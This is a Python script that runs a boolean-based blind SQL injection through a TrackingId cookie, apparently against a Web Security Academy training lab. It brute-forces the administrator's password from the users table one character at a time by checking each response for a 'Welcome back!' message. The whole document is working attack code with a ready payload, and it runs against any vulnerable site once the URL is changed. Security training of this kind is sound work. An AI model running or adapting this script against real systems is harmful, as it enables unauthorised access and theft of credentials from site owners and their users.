import requests
import string

# Base URL of the vulnerable endpoint
base_url = 'https://0a7a00b404482234812b61fc00190023.web-security-academy.net/filter?category=Pets'

# Initial TrackingId cookie value (replace with yours)
tracking_id_base = 'XdMaXSHmFkBBv50x'

# The session cookie value (replace with your current valid session)
session_cookie = 'WPXkCRHQAbZYU8hweN3cdLjeNj7ogWtM'

# The string that appears only when the condition is TRUE
success_indicator = "Welcome back!"

# Characters to test - adjust as needed
charset = string.ascii_letters + string.digits + string.punctuation

# Maximum length of password to extract (adjust to your needs)
max_password_length = 30

def extract_password():
    password = ''
    print("Starting password extraction...")

    for position in range(1, max_password_length + 1):
        found_char = False
        for char in charset:
            # Construct payload for the TrackingId cookie
            # The payload checks if the character at the current position matches 'char'
            payload = f"{tracking_id_base}' AND SUBSTRING((SELECT password FROM users WHERE username='administrator'),{position},1)='{char}'--"

            cookies = {
                'TrackingId': payload,
                'session': session_cookie
            }

            response = requests.get(base_url, cookies=cookies)

            # Debug prints to see what's happening
            print(f"Trying position {position} with char '{char}': status code {response.status_code}")
            print(f"Response snippet: {response.text[:200]}")

            # Check if the success indicator is present in the response
            if success_indicator in response.text:
                password += char
                print(f"[+] Found character at position {position}: '{char}'")
                found_char = True
                break

        if not found_char:
            print("[*] End of password reached or character not in charset.")
            break

    print("\n[✅] Administrator password:", password)

if __name__ == "__main__":
    extract_password()
